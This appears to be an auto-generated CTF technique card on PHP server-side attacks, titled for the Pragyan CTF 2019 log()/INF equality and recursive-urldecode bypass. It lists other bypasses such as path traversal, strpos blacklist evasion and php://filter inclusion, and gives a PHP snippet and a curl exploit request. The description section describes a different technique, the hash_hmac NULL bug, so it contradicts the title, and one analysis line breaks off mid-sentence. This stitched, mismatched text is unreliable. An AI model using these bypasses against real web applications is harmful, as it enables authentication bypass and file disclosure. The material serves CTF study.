# CTF Web - Server-Side Injection Attacks - PHP log()/INF Math Equality + Recursive urldecode() (Pragyan CTF 2019)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A7459294A988869E`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/server-side.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side.md#php-type-juggling
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `authentication_bypass`
**Platform:** CTF Skills
**Difficulty:** 

## Description

PHP's hash_hmac() returns NULL (with a warning, not a fatal error) when the $data argument is an array instead of a string. Sending nonce[]=x via POST forces the parameter to be an array, making the HMAC output predictable since hash_hmac('sha256', NULL, $secret) is equivalent to hash_hmac('sha256', '', $secret) -- but more critically, when the $key argument receives NULL from a prior broken hash_hmac, all subsequent HMAC computations use an empty key.

## Concept

PHP's hash_hmac() returns NULL (with a warning, not a fatal error) when the $data argument is an array instead of a string. Sending nonce[]=x via POST forces the parameter to be an array, making the HMAC output predictable since hash_hmac('sha256', NULL, $secret) is equivalent to hash_hmac('sha256', '', $secret) -- but more critically, when the $key argument receives NULL from a prior broken hash_hmac, all subsequent HMAC computations use an empty key.

## Objective

Apply the documented PHP log()/INF Math Equality + Recursive urldecode() (Pragyan CTF 2019) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- PHP loose comparison (==) performs implicit type conversion, leading to unexpected equality results that bypass authentication and validation checks.
- PHP Type Juggling
- PHP include, require, require_once accept dynamic paths. Combined with php://filter, leak source code without execution.
- PHP File Inclusion / php://filter
- Python's str.format() method allows attribute/index traversal on format arguments. When user input reaches .format(obj), attackers can access arbitrary attributes of the passed obj
- Python str.format() Attribute Traversal (PlaidCTF 2017)
- PHP's hash_hmac() returns NULL (with a warning, not a fatal error) when the $data argument is an array instead of a string. Sending nonce[]=x via POST forces the parameter to be an
- PHP hash hmac Returns NULL with Array Input (AceBear 2018)
- Filter strips ../ with a single str_replace('../', '', $path) pass. The payload ....// contains ../ exactly once in the middle — after removal, the surrounding characters collapse
- Recursive-Replace Traversal ....// (35C3 2018)
- Validation casts the parameter to (int) and compares against a blacklist, but the raw string is later concatenated into a filesystem path. (int) "-4133353959107185265/../../admin"
- PHP (int) Cast Leading-Number Traversal (35C3 2018)
- PHP blocks LFI targets with if (strpos($file, '/etc/passwd') == true) die();. strpos returns the *position* of the substring (or false), so the filter only blocks paths that contai
- strpos Substring-Match Blacklist Bypass (TUCTF 2018)
- /robots.txt serves different bodies depending on the User-Agent. Humans (default UAs) see a decoy file; crawler UAs such as Googlebot/2.1 see the real Disallow: list — which is whe
- User-Agent-Gated robots.txt (TAMUctf 2019)
- 1 — INF == INF: PHP's log()/log10() of a huge float returns INF, and INF == INF is true. A gate like
- PHP log()/INF Math Equality + Recursive urldecode() (Pragyan CTF 2019)

## Tools

curl, file, python

## Phases

### analysis: Recognize PHP log()/INF Math Equality + Recursive urldecode() (Pragyan CTF 2019)

1 — INF == INF: PHP's log()/log10() of a huge float returns INF, and INF == INF is true. A gate like

### exploitation: PHP log()/INF Math Equality + Recursive urldecode() (Pragyan CTF 2019)

Apply the documented php log()/inf math equality + recursive urldecode() (pragyan ctf 2019) technique with challenge-specific parameters and inspect the result.

```php
$a = hash('sha256', $a);              // 64 hex chars, e.g. "a..." -> string
$a = (log10($a ** 0.5)) ** 2;         // "a..." ** 0.5 -> INF, log10(INF) -> INF, **2 -> INF
if ($c > 0 && $d > 0 && $d > $c && $a == $c*$c + $d*$d) { /* pass */ }
```

### analysis: PHP log()/INF Math Equality + Recursive urldecode() (Pragyan CTF 2019) (implementation 2)

Apply the documented php log()/inf math equality + recursive urldecode() (pragyan ctf 2019) technique with challenge-specific parameters and inspect the result.

Documented artifact:
WoAHh! -> %57oAHh! -> %2557oAHh! -> ... (10 layers) -> %2525252525252525252557oAHh!

### analysis: PHP log()/INF Math Equality + Recursive urldecode() (Pragyan CTF 2019) (implementation 3)

Apply the documented php log()/inf math equality + recursive urldecode() (pragyan ctf 2019) technique with challenge-specific parameters and inspect the result.

```bash
curl 'http://target/?val1=a&val2=1&val3=1&val4=7E1000&val5=a&val6=%2525252525252525252557oAHh!'
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/server-side.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side.md#php-type-juggling
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side.md#php-file-inclusion-phpfilter
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side.md#python-strformat-attribute-traversal-plaidctf-2017
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side.md#php-hash-hmac-returns-null-with-array-input-acebear-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side.md#recursive-replace-traversal-35c3-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side.md#php-int-cast-leading-number-traversal-35c3-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side.md#strpos-substring-match-blacklist-bypass-tuctf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side.md#user-agent-gated-robotstxt-tamuctf-2019
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side.md#php-loginf-math-equality-recursive-urldecode-pragyan-ctf-2019

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
